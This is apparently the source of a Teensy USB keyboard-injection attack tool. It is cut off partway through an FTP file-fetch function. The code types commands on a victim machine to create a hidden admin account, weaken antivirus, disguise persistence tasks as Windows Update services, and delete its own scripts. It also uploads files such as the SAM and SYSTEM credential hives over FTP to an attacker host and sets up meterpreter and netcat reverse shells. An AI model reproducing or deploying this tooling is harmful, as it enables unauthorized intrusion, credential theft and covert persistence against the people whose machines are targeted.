  
  /** 
  
      ################################################
      ##########     HID TEENSY SPLOIT      ##########
      ################################################
        Author: Mike Czumak (T_v3rn1x) @SecuritySift
                     www.securitysift.com   
      ################################################
      
      The following teensy sketch is designed to automate several tasks including:
      - admin acct creation (windows only, requires admin privs)
      - limited AV bypass via folder-level scanning exceptions (windows only, requires admin privs)
      - remote file download and upload (windows and mac)
      - privilege escalation (mac only, limited to pre-Mavericks)
      - remote shell accces (windows and mac)
      - remote RDP access (windows only)
  
      In it's current state it's more a demo of what can be done with Teensy with much room for
      expansion and improvement (both functionality and coding) 
      
      It's been tested on Mac (Maverick and earlier), Windows XP and Windows 7 and on 
      Teensy 3.1.  
      
      Some of the functions utilize slighlty modified versions of scripts found on the webz
      as well as Offsec's Peensy code: https://github.com/offensive-security/hid-backdoor-peensy
  
      You are free to copy, modify, and reuse any or all of this code as long as you 
      maintain original author attribution and do not incorporate it into any commercial
      product or service. Be sure to only execute this sketch on targets for which you 
      have expressed permission!
      
  **/
  
  /** 
      ################################################
      ###############      CONFIG       ##############
      ################################################
       set common global variables used in functions   
      ################################################
  **/
  
  /** 
      universal variables -- OS-independent variables used across multiple functions
      
      global vars are being used for configuration as multiple functions require ability to access
      and in some cases, set the value for these variables and flags. 
  **/
  
  // remote ips/ports/urls for shells, downloads, and uploads
  const char *remote_ip = "﻿192.168.1.1"; // ip for establishing remote shell connection
  const char *remote_met32_port = "4444"; // port for establishing remote 32-bit meterpreter connection
  const char *remote_met64_port = "4445"; // port for establishing remote 64-bit meterpreter connection
  const char *remote_tcp32_port = "4446"; // port for establishing remote 32-bit reverse tcp connection
  const char *remote_nc_port = "5555"; // secondary port for fallback netcat shell only
  const char *remote_url = "http://﻿192.168.1.1/"; // url for downloading remote files to machine
  const char *remote_ftp = "﻿192.168.1.1"; // ftp server for get/put of files to/from target machine
  
  // users/passwords/ssh keys -- ssh key used for plink registry modification 
  const char *remote_user = "remoteuser";  // username for any credentialed communications such as ftp or plink tunnel
  const char *remote_pass = "remoteuser";  // password for any credentialed communications such as ftp or plink tunnel
  const char *local_user = "r00ted"; // username to use when creating local admin account 
  const char *local_pass = "r00ted"; // password to use when creating local admin account 
  const char *ssh_key = "﻿0x10001,[PUT KEY HERE]";
  
  // the lock leds (CAPS/NUM/SCROLL) are used as binary indicators to communicate the results of a script to the Teensy
  // this sketch only uses a single key (NUMLOCK) though it could be modified to use a different key or multiple keys to 
  // communicate more than one data point from each script; these are not used in the Mac script (will be ignored)
  
  const char *lock_type = "NUMLOCK"; // set to desired lock led to use for setting state (NUMLOCK or CAPSLOCK or SCROLLLOCK)
  unsigned int lock_check_attempts = 2; // number of attempts to check lock key led status to validate script results
  unsigned int lock_check_wait = 1000; // amount of time in milliseconds to wait between attempts to check lock key led status
  boolean dip_on = true; // set to true if a dip switch is attached
  boolean persistent_shell = true; // set to true if you want to attempt a persistent shell
  
  // DIP switch pin initialization; change these pin values depending on your Teensy model (2.0 vs. 3.0) and dip switch pin count
  // currently set for a 4 switch DIP on Teensy 3.1
  unsigned int dip1 = 12; 
  unsigned int dip2 = 11;
  unsigned int dip3 = 10;
  unsigned int dip4 = 9;
  
  // Teensy 3.0 has LED on 13
  const int led_pin = 13;

  // used to set target OS if no DIP switch is attached; ignore if you are using a DIP switch
  // if is_Win is set to true a subsequent function will determine the flavor (XP or 7+)
  struct _OS { 
    unsigned int is_Mac : 1; // please note this is the bit field size, not a boolean value. Don't change!
    unsigned int is_Win: 1;  
  } OS = {0,0}; // if dip_on is set to false, you'll need to set the target OS manually here (only set one!)
  
  // various flags used to maintain state between functions based on boolean checks communicated via LED state
  // DON'T CHANGE -- these are bit field sizes, not boolean values!
  struct _flags { 
    unsigned int is_user : 1;  
    unsigned int is_admin : 1; 
    unsigned int is_win7 : 1;
    unsigned int is_64bit : 1;
    unsigned int persist : 1;
  };
  
  _flags flag = {0,0,0,0,0}; // initialize all check flags to false; subsequent OS-dependent functions will set as needed
                           // DON'T CHANGE -- these will be set automatically
  
  
  /** 
      Windows variables -- Variables only used in Windows-specific functions   
  **/

  // names to use when creating tasks on target
  const char *win_netcat_task_name = "WindowsUpdateNcTaskSystemService";   // name to use for netcat scheduled task
  const char *win_python_task_name = "WindowsUpdatePyTaskSystemService";   // name to use for python scheduled task
  const char *win_vbscript_task_name = "WindowsUpdateVBTaskSystemService"; // name to use for vbscript scheduled task
  const char *win_powershell_task_name = "WindowsUpdatePSTaskSystemService"; // name to use for powershell scheduled task
  const char *win_local_target_folder ="C:\\temp\\a1b2c3d4e5f6g7h8i9j0\\"; // location on victim machine where exe's and other files 
                                                                           // will be downloaded and a target for AV circumvention
                                                                           // will attempt to create new folder using this value (fails quietly if exists)
  
  // file names to use when creating persistent shells on target machine
  const char *win_python_file_name = "shell.py"; // name to use when creating persistent python shell on target
  const char *win_vbscript_file_name = "shell.exe"; // name to use when creating persistent vbscript shell on target
  const char *win_psscript_file_name = "shell.ps1"; // name to use when creating persistent powershell shell on target
  
  // remote files to fetch from attacking machine -- modify if you have these saved under different names
  const char *netcat_remote_file = "nc.exe";
  const char *meterpreter_remote_file = "shell.exe";
  const char *plink_remote_file = "plink.exe";
  
  // array of remote files to fetch from target machine
  char win_target_files[][50] = {
                                 "C:\\windows\\system32\\config\\sam", 
                                 "C:\\windows\\system32\\config\\system"
                                };

  
  /** 
      Mac variables -- Variables only used in Mac-specific functions 
  **/
  
      // placeholder for mac-specific variables
      
  /** 
    ################################################
    #############   COMMON FUNCTIONS     ###########
    ################################################
  **/
  
  /** fetch led keys **/
  
  int ledKeys(void) {return int(keyboard_leds);}
  
  /** check state of designated lock key **/
  
  boolean isLockOn(void) {
      if (lock_type == "NUMLOCK"){return ((ledKeys() & 1) == 1) ? true : false;}
      if (lock_type == "CAPSLOCK"){return ((ledKeys() & 2) == 2) ? true : false;}
      if (lock_type == "SCROLLLOCK"){return ((ledKeys() & 4) == 4) ? true : false;}
  }    
  
  /** toggle the designated lock key **/
  
  void toggleLock(void) {
      if (lock_type = "NUMLOCK"){
            Keyboard.set_key1(KEY_NUM_LOCK);
      } else if (lock_type = "CAPSLOCK") {
            Keyboard.set_key1(KEY_CAPS_LOCK);
      } else if (lock_type = "SCROLLLOCK") {
            Keyboard.set_key1(KEY_SCROLL_LOCK);
      }
      Keyboard.send_now();
      clearKeys();
  }
  
  /** reset LED state **/
  
  void lockLEDReset(void) {
      if (isLockOn()) {
          toggleLock();
      }
  }
  
  /** from offensive security peensy code set **/
  
  void blink_fast(void) {
	unsigned int blinkcounter=0;
        unsigned int blinkrate=5;
	for(blinkcounter=0; blinkcounter!=blinkrate; blinkcounter++) {
		digitalWrite(led_pin, HIGH);
		delay(lock_check_wait);
		digitalWrite(led_pin, LOW);
		delay(lock_check_wait);
	}
  }  
  
  /** 
     Wait for OS to be ready before script execution
     Slightly mod'd version from Offsec Peensy code
  **/
  
  void wait_for_drivers(void) {
    boolean numLockTrap = isLockOn();
    while(numLockTrap == isLockOn()) {
        blink_fast();
        toggleLock();
        delay(lock_check_wait);
    }
    toggleLock();
    delay(lock_check_wait);
  }
  
  /** check result of script using designated lock key LED as defined in config section **/
  
  boolean checkResult (void) {
      unsigned int i = 0;
      do  {
          delay(lock_check_wait);
          if (isLockOn()) {
    	  toggleLock();
    	  delay(700);
    	  return true;
          }
           i++;
      } 
      while (!isLockOn() && (i<lock_check_attempts)) ;
          return false;
  }
  
  /** initialize Dip Switches **/
  
  void initDipSwitch(void) {
      pinMode(dip1, INPUT_PULLUP);
      pinMode(dip2, INPUT_PULLUP);
      pinMode(dip3, INPUT_PULLUP);
      pinMode(dip4, INPUT_PULLUP);
      delay(500);
    }
    
  /** reset Keyboard keys **/
    
  void clearKeys (){
      delay(200);
      Keyboard.set_key1(0); 
      Keyboard.set_key2(0);
      Keyboard.set_key3(0);
      Keyboard.set_key4(0);
      Keyboard.set_key5(0);
      Keyboard.set_key6(0);
      Keyboard.set_modifier(0);
      Keyboard.send_now(); 
  }
    
  /** set and send keystroke and clears key afterwards**/
    
  void sendKey(uint8_t keyin){
      Keyboard.set_key1(keyin);
      Keyboard.send_now();
      clearKeys();
      delay(200);
  }
  
  
  /** convert port into hex **/
  
  char* makePortHex(char *hextype, char *scripttype) {
      unsigned short port;
      char tempporthex[20];
      char *porthex = NULL; 
      const char *targetport = "4444"; // default port in case global var not defined
      
      // set the appropriate port number based on target script
      if (scripttype == "met32") {
          targetport = remote_met32_port;
      } else if (scripttype == "met64") {
          targetport = remote_met64_port;
      }  else if (scripttype == "tcp32") {
          targetport = remote_tcp32_port;
      }
        
      port = atoi(targetport); // convert string to integer
      
      if (hextype=="vbscript"){  
          sprintf(tempporthex, "%.2x %.2x",(port >> 8 & 0xff), (port & 0xff));
      } else if (hextype == "python") { 
          sprintf(tempporthex, "\\x%.2x\\x%.2x",(port >> 8 & 0xff), (port & 0xff));
      } else if (hextype == "powershell"){
          sprintf(tempporthex, "$rport=0x%.2x,0x%.2x;",(port >> 8 & 0xff), (port & 0xff));
      }
      
      // copy temp hex value to return variable
      porthex=(char*)malloc(strlen(tempporthex)+1);
      strcpy(porthex,tempporthex);
      return porthex;
  }
  
  /** convert each octet of the char string remote_ip into hex  **/
  
  char* makeIPHex(char *hextype) {
      unsigned int oct, oct1, oct2, oct3, oct4, i;
      char tempiphex[32]; // hold local iphex value
      char *iphex = NULL; // return iphex
      char *tempip = NULL;
    
      // make a copy of remote_ip to use in modifying function strtok
      tempip=(char*)malloc(strlen(remote_ip)+1);
      strcpy(tempip,remote_ip);
      
      // grab each octet of the copy of remote_ip to convert to hex 
      oct1 = atoi(strtok(tempip, "."));
      i = 2;
      while (i < 5){
        oct = atoi(strtok (NULL, "."));
        switch (i){
         case 2:
          oct2 = oct;
          break;
         case 3:
          oct3 = oct;
          break;
         case 4:
          oct4 = oct; 
          break;
         default:
           break;
        } 
        i++;  
      }
      
      // format the return value according to hextype argument
      if (hextype=="vbscript"){ 
          sprintf(tempiphex, "%.2x %.2x %.2x %.2x", oct1,oct2,oct3,oct4);
      } else if (hextype == "python") {
          sprintf(tempiphex, "\\x%.2x\\x%.2x\\x%.2x\\x%.2x", oct1,oct2,oct3,oct4);
      } else if (hextype == "powershell"){
          sprintf(tempiphex, "$rhost=0x%.2x,0x%.2x,0x%.2x,0x%.2x;", oct1,oct2,oct3,oct4);
      }
      
      free(tempip); // free memory
      
      // copy temp hex value to return variable
      iphex=(char*)malloc(strlen(tempiphex)+1);
      strcpy(iphex,tempiphex);
      return iphex;
  }
  
  /** 
    ################################################
    ############   WINDOWS FUNCTIONS     ###########
    ################################################
  **/
  
  /** ============= Prompts/Windows/Keys ============= **/
  
  /** minimize all open windows **/
  
  void win_minWindows(void) {
      delay(300);
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.set_key1(KEY_M);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** restore all previously-minimized windows **/
  
  void win_restoreWindows(void) {
      delay(300);
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.send_now();
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI | MODIFIERKEY_SHIFT);
      Keyboard.send_now();
      Keyboard.set_key1(KEY_M);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** close the current window **/
  
  void win_closeWindow(void) {
      delay(300);
      Keyboard.set_modifier(MODIFIERKEY_ALT);
      Keyboard.set_key1(KEY_F4);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** equivalent of Winkey + R **/
  
  void win_run(void) {
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.set_key1(KEY_R);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** open cmd.exe as admin **/
  
  void win_openCmd(void) {
      delay(300);
      win_run();
      Keyboard.print("cmd.exe");
      Keyboard.set_key1(KEY_ENTER);
      Keyboard.send_now();
      Keyboard.send_now();
      clearKeys();
  }
  
  
  /** open cmd.exe as admin - alt version for VM testing**/
  
  void win_openCmdAlt(void) {
      delay(300);
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.send_now();
      clearKeys();
      Keyboard.print("cmd.exe");
      Keyboard.set_modifier(MODIFIERKEY_CTRL);
      Keyboard.send_now();
      Keyboard.set_modifier(MODIFIERKEY_CTRL | MODIFIERKEY_SHIFT);
      Keyboard.send_now();
      Keyboard.set_key1(KEY_ENTER);
      Keyboard.send_now();
      clearKeys();
      delay(500);
      sendKey(KEY_LEFT); 
      delay(200);
      sendKey(KEY_ENTER); // confirm security prompt
  }
  
      
  /** open powershell **/
  
  void win_openPowershell(void) {
      delay(300);
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.send_now();
      clearKeys();
      Keyboard.println("powershell");
  }
  
  /** send ctrl-alt-del sequence **/
  
  void win_sendCtrlAltDel(void) {
      Keyboard.set_modifier(MODIFIERKEY_CTRL);
      Keyboard.send_now();
      Keyboard.set_modifier(MODIFIERKEY_CTRL | MODIFIERKEY_ALT);
      Keyboard.send_now();
      Keyboard.set_key1(KEY_DELETE);
      Keyboard.send_now();
      clearKeys();
  }
  
  /** open python prompt **/
  
  void win_openPythonPrompt(char *path) {
      Keyboard.set_modifier(MODIFIERKEY_RIGHT_GUI);
      Keyboard.set_key1(KEY_R);
      Keyboard.send_now();
      clearKeys();
      delay(300);
      Keyboard.print(F(path));
      Keyboard.println("python");
  }
  
  /** Lock the workstation **/
  
  void win_lockWS(void) { 
      win_openCmd();
      delay(200);
      Keyboard.println("rundll32.exe user32.dll LockWorkStation");
  }
  
  
  /** Restart the workstation **/
    void win_restartWS(void) { 
      win_run();
      delay(200);
      Keyboard.println("shutdown -r -t 0");
      Keyboard.set_key1(KEY_ENTER); // to address the prompt
      Keyboard.send_now();
      clearKeys();
  }
  
  /** Toggle the desired "lock" key as defined in the config section **/
  
  void win_toggleLockKey(char key) {
      win_openCmd(); // open cmd.exe
      Keyboard.print(F("echo Set WshShell = WScript.CreateObject(\"WScript.Shell\"): WshShell.SendKeys \"{"));
      Keyboard.print(F(key));
      Keyboard.println(F("}\"' > presslock.vbs"));
      delay(400);
      Keyboard.println(F("cscript presslock.vbs"));
      delay(2000);
      win_deleteFile(win_local_target_folder, "presslock.vbs");
  }
  
  /** ============= File management & disk cleanup ============= **/
  
  /** 
      create a directory; can be useful to have a known location for file download/creation and AV exceptions
      use win_local_target_folder variable declared in config section if you want to create a location for file and 
      script storage that doesn't already exist on the machine (e.g. C:\\temp\). Even if it does exist, it will fail
      gracefully
  **/
  
  void win_createFolder(const char *path) {
      win_openCmd();
      delay(300);
      Keyboard.print(F("mkdir "));
      delay(300);
      Keyboard.println(F(path));
      delay(300);
      Keyboard.println("exit");
  }
  
  /** delete a file -- use for script cleanup **/
  
  void win_deleteFile(const char *path, const char *filename) {
      win_openCmd();
      delay(500);
      Keyboard.print(F("del "));
      delay(300);
      Keyboard.print(F(path));
      delay(300);
      Keyboard.println(filename);
      delay(500);
      Keyboard.println("exit");
  }
  
  /** 
      Not currently used in this sketch
      
      Run disk cleanup utlitity or empty the recycle bin. Not forensic cleanup but better than nothing 
      
      With the winDeleteFile function you should not have to use this but if you find yourself in need of a cleanup script you may choose to 
      use / modify as needed. 
      
  **/
  
  void win_diskCleanup(void) {
      delay(200);
      if (flag.is_admin) { // use cleanmgr to empty recycle bin, temp files, etc; this can be error prone as it's currently GUI based!
          win_run();
          Keyboard.println("c:\\windows\\system32\\cleanmgr.exe /sageset:55555"); // arbitrarily chosen profile number to avoid existing sageset profile 
          delay(2000);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_SPACE);  // Options can differ based on account 
          sendKey(KEY_DOWN);
          sendKey(KEY_SPACE);  // These should at least select "Recycle Bin"
          sendKey(KEY_DOWN); 
          sendKey(KEY_SPACE);  // and temporary internet files
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN);
          sendKey(KEY_DOWN); // make sure we key down to last options
          sendKey(KEY_TAB);
          sendKey(KEY_ENTER); // "Ok"
          delay(200);
          Keyboard.println(""); // This was necessary for next cmd to execute during testing
          delay(500);
          win_run();
          Keyboard.println("c:\\windows\\system32\\cleanmgr.exe /sagerun:55555"); 
      } else { // can't use cleanmgr, empty recycle bin only from gui
          win_openCmd();
          Keyboard.println("start shell:RecycleBinFolder");
          delay(300);
          sendKey(KEY_TAB);
          sendKey(KEY_TAB);
          sendKey(KEY_TAB);
          sendKey(KEY_ENTER); // "Empty Recycle Bin"
          delay(300);
          sendKey(KEY_ENTER); // Confirm "Yes"
          delay(300);
          win_closeWindow();
          delay(300);
      }
      //Keyboard.println("exit");
      win_closeWindow(); 
  }
  
  /** ============= Check Scripts ============= **/
  
  /** 
      The following "check" scripts return boolean values based on tested conditions (is user an admin?, does file exist?, etc).
      The results are communicated to the Teensy via LED states (CAPSLOCK, NUMLOCK). In addition to returning a boolean value
      some checks may also set a flag (see config section). Maintaining this state via flags is preferred if additional functions
      need to check the same state later in the program logic in order to avoid the overhead of re-running the script 
  **/
  
  /** check if the current user is an administrator **/
  
  boolean win_checkIfAdmin() {
      lockLEDReset(); // reset state of lock key to off
      win_openCmd();
      delay(500);
      const char *scriptname = "admincheck.vbs";
      Keyboard.print(F("echo Set objNetwork = CreateObject(\"Wscript.Network\") : "));
      Keyboard.print(F("strComputer = objNetwork.ComputerName : "));
      Keyboard.print(F("strUser = objNetwork.UserName : "));
      Keyboard.print(F("strObject = \"WinNT://\" ^& strComputer ^& \"/Administrators\" : "));
      Keyboard.print(F("Set objGroup = GetObject(strObject) : For Each objUser in objGroup.Members : "));
      Keyboard.print(F("If LCase(objUser.Name) = LCase(strUser) Then : Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      Keyboard.print(F(lock_type));
      Keyboard.print(F("}\" : End If : Next >"));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("exit");
      
      win_deleteFile(win_local_target_folder, scriptname); // delete script file
      
      delay(2000);
      
      if (checkResult()) {
        flag.is_admin = 1; // if lock led is on, the current user is an admin
        return true;
      }
      return false;
  }
  
  /** checks if a given program is installed on the machine **/
  
  boolean win_checkIfInstalled(char *program_name) {
      lockLEDReset(); // reset state of lock key to off
      win_openCmd();
      delay(500);
      const char *scriptname = "installcheck.vbs";
      Keyboard.print(F("echo Const HKLM = ^&H80000002 : "));
      delay(200);
      Keyboard.print(F("strKeyPath = \"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\\" : "));
      delay(200);
      Keyboard.print(F("strValueName = \"DisplayName\" : "));
      delay(200);
      Keyboard.print(F("Set objReg = GetObject(\"winmgmts://./root/default:StdRegProv\") : "));
      delay(200);
      Keyboard.print(F("objReg.EnumKey HKLM, strKeyPath, arrSubkeys : "));
      delay(200);
      Keyboard.print(F("For Each subkey In arrSubkeys : "));
      delay(200);
      Keyboard.print(F("intRet = objReg.GetStringValue(HKLM, strKeyPath ^& subkey, strValueName, strValue) : "));
      delay(200);
      Keyboard.print(F("If inStr(strValue, \""));
      delay(200);
      Keyboard.print(F(program_name));
      delay(200);
      Keyboard.print(F("\") Then : Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      delay(200);
      Keyboard.print(F(lock_type));
      delay(200);
      Keyboard.print(F("}\" : End If : Next >"));
      delay(200);
      Keyboard.print(F(win_local_target_folder));
      delay(200);
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("exit");
      
      win_deleteFile(win_local_target_folder, scriptname); // delete script file
      
      if (checkResult()) {
        return true;
      }
      return false;
  }
  
  /** 
      check if a user exists on the system; useful if you created a new user
      (via win_addUser()) and want to verify the operation was successful
  **/
  
  boolean win_checkIfUser(void) {
      lockLEDReset(); // reset state of lock key to off
      win_openCmd();
      delay(500);
      const char *scriptname = "usercheck.vbs";
      Keyboard.print(F("echo Set objNetwork = CreateObject(\"Wscript.Network\") : "));
      Keyboard.print(F("strComputer = objNetwork.ComputerName : "));
      Keyboard.print(F("strObject = \"WinNT://\" ^& strComputer ^& \"\" : "));
      Keyboard.print(F("Set objGroup = GetObject(strObject) : "));
      Keyboard.print(F("objGroup.Filter = Array(\"user\") : "));
      Keyboard.print(F("For Each objUser in objGroup : "));
      Keyboard.print(F("If objUser.Name = \""));
      Keyboard.print(F(local_user));
      Keyboard.print(F("\" Then : Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      Keyboard.print(F(lock_type));
      Keyboard.print(F("}\" : End If : Next >"));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("exit");
      
      win_deleteFile(win_local_target_folder, scriptname); // delete script file 
    
      if (checkResult()) {
        return true;
      }
      return false;
  }
  
  /** check if a file exists on the filesystem
      useful if you download a file via one of the "fetch" functions
      and want to verify success
  **/
  
  boolean win_checkIfFile(const char *filepath, const char *filename) {
      lockLEDReset(); // reset state of lock key to off
      win_openCmd();
      delay(500);
      const char *scriptname = "filecheck.vbs";
      Keyboard.print(F("echo ﻿Set objFSO = CreateObject(\"Scripting.FileSystemObject\") : If objFSO.FileExists(\""));
      delay(200);
      Keyboard.print(F(filepath));
      delay(200);
      Keyboard.print(F(filename));
      delay(200);
      Keyboard.print(F("\") Then : Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      delay(200);
      Keyboard.print(F(lock_type));
      delay(200);
      Keyboard.print(F("}\" : "));
      Keyboard.print(F("End If >"));
      delay(200);
      Keyboard.print(F(win_local_target_folder));
      delay(200);
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      delay(200);
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("cd \\ && exit");
      delay(1000);
      win_deleteFile(win_local_target_folder, scriptname); // delete script file 
      delay(1000);
      if (checkResult()) {
        return true;
      }
     return false;
  }
  
  /** 
      Verify that you're connected to the remote ip (as defined in the config section)
      useful if you want to verify success of remote shell
  **/
  
  boolean win_checkIfConnected() {
      lockLEDReset(); // reset state of lock key to off
      win_openCmd();
      delay(500);
      const char *scriptname = "netstatcheck.vbs";
      Keyboard.print(F("echo ﻿Set WshShell = CreateObject(\"Wscript.Shell\") : "));
      Keyboard.print(F("set WshExec = WshShell.Exec(\"netstat -an\") : "));
      Keyboard.print(F("Do While Not WshExec.StdOut.AtEndOfStream : "));
      Keyboard.print(F("outline = WshExec.StdOut.ReadLine() : "));
      Keyboard.print(F("If ((InStr(outline, \""));
      Keyboard.print(F(remote_ip));
      Keyboard.print(F("\")) And (Instr(outline, \"ESTABLISHED\"))) Then : "));
      Keyboard.print(F("Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      Keyboard .print(F(lock_type));
      Keyboard.print(F("}\" : wscript.quit : "));
      Keyboard.print(F("End If : Loop >"));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("exit");
        
      win_deleteFile(win_local_target_folder, scriptname); // delete script file 
      
      if (checkResult()) {
        return true;
      }
     return false;
  }
    
  /** 
      Checks version of windows. Currently this is a boolean/binary check for Win XP. 
      Used to determine if it should proceed with the vbscript-based XP functions or the PowerShell-based functions.
  **/
  
  boolean win_checkIfWinXP(void) {
      lockLEDReset(); // reset state of lock key to off
      win_openCmd();
      delay(2000);
      const char *scriptname = "oscheck.vbs";
      Keyboard.print(F("echo ﻿Set SystemSet = GetObject(\"winmgmts:\").InstancesOf(\"Win32_OperatingSystem\"): "));
      Keyboard.print(F("for each System in SystemSet : OS = System.Caption : "));
      Keyboard.print(F("if inStr(OS, \"Windows XP\") Then : "));
      Keyboard.print(F("Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      Keyboard.print(F(lock_type));
      Keyboard.print(F("}\" : "));
      Keyboard.print(F("End If : Next >"));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("exit");
      
      win_deleteFile(win_local_target_folder, scriptname); // delete script file 
      
      if (!checkResult()) {
        flag.is_win7 = 1;
        return true; // if designated lock led is on, then it's a Windows XP machine
      }
     return false;
  }
  
  /** 
      Check for Windows architecture using vbscript. 
      slightly mod'd version of Offsec Peensy function
  **/
  
  boolean win_checkArch(void) {
      const char *scriptname = "arch.vbs";
      win_openCmd(); // open cmd.exe
      delay(300);
      Keyboard.print(F("echo If Is64Bit Then: Set WshShell = WScript.CreateObject(\"WScript.Shell\"): WshShell.SendKeys \"{NUMLOCK}\"':End If > "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      Keyboard.print(F("echo Function Is64Bit(): Is64Bit = False: Dim colOS : Set colOS = GetObject(\"WinMGMTS://\").ExecQuery(\"SELECT AddressWidth FROM Win32_Processor\",,48): Dim objOS: For Each objOS In colOS: If objOS.AddressWidth = 64 Then Is64Bit = True >> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      Keyboard.print(F("echo Next: End Function >> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(700);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(scriptname);
      delay(500);
      Keyboard.println("exit");
      win_deleteFile(win_local_target_folder, scriptname); // delete script file 
      delay(500);
      if (checkResult()) {
        flag.is_64bit = 1; // if caps is on, then arch = 64-bit exists
      }
  }
  
  /** 
      Checks for the presence of the task created by win_create____ScheduledTask()
  **/
     
  boolean win_checkForTask(const char *taskname) {
      const char *script_name = "\\taskcheck.vbs";
      win_openCmd(); // open cmd.exe
      delay(300);
      Keyboard.print(F("echo ﻿function runCommand(command) : Dim objShell, objCmdExec : Set objShell = CreateObject(\"Wscript.Shell\") : set objCmdExec = objshell.exec(command): runCommand =objCmdExec.StdOut.ReadAll : end function : "));
      Keyboard.print(F("result = runCommand(\"cmd /c schtasks /query | findstr "));
      Keyboard.print(F(taskname));
      Keyboard.print(F("Set WshShell = WScript.CreateObject(\"WScript.Shell\"):WshShell.SendKeys \"{"));
      Keyboard.print(F(lock_type));
      Keyboard.print(F("}\" : End If >"));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(300);
      Keyboard.print("cscript ");
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(500);
      Keyboard.println("exit");
      win_deleteFile(win_local_target_folder, script_name);
      
      if (checkResult()) {
        return true; // if caps is on, then the task exists
      }
  }
  
  /** ============= File Transfer/Networking ============= **/
  
  /** put file to remote server from victim machine via FTP **/
  
  void win_putFileFTP(char *filepath) {
      const char *script_name = "\\ftpscript.txt";
      delay(200);
      win_openCmd();
      delay(200);
      Keyboard.print("@echo open ");
      delay(200);
      Keyboard.print(F(remote_ftp)); // ip of remote ftp server
      delay(200);
      Keyboard.print(F("> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.print(F("@echo "));
      delay(200);
      Keyboard.print(F(remote_user)); // ftp user
      delay(200);
      Keyboard.print(F(">> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.print(F("@echo "));
      delay(200);
      Keyboard.print(F(remote_pass)); // ftp pass
      delay(200);
      Keyboard.print(F(">> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.print(F("@echo bin >> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.print(F("@echo PUT "));
      delay(200);
      Keyboard.print(F(filepath)); // path and name of file to put
      delay(200);
      Keyboard.print(F(">> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.print(F("@echo quit>> "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.print("ftp -s:");
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(script_name);
      delay(200);
      Keyboard.println("exit");
      delay(500);
      win_deleteFile(win_local_target_folder, script_name); // cleanup script file
  }
  
  /** fetch file from remote server via FTP; takes one arg (filename); uses remote ftp IP defined in config section **/
  
  void win_fetchFileFTP(const char *filename) {
      delay(500);
      win_openCmd();
      delay(500);
      Keyboard.print(F("cd "));
      Keyboard.println(F(win_local_target_folder)); // move to target directory on victim machine
      Keyboard.print("@echo open ");
      Keyboard.print(F(remote_ftp)); // ip of remote ftp server
      Keyboard.println(F("> ftpscript.txt"));
      Keyboard.print(F("@echo "));
      Keyboard.print(F(remote_user)); // ftp user
      Keyboard.println(F(">> ftpscript.txt"));
      Keyboard.print(F("@echo "));
      Keyboard.print(F(remote_pass)); // ftp pass
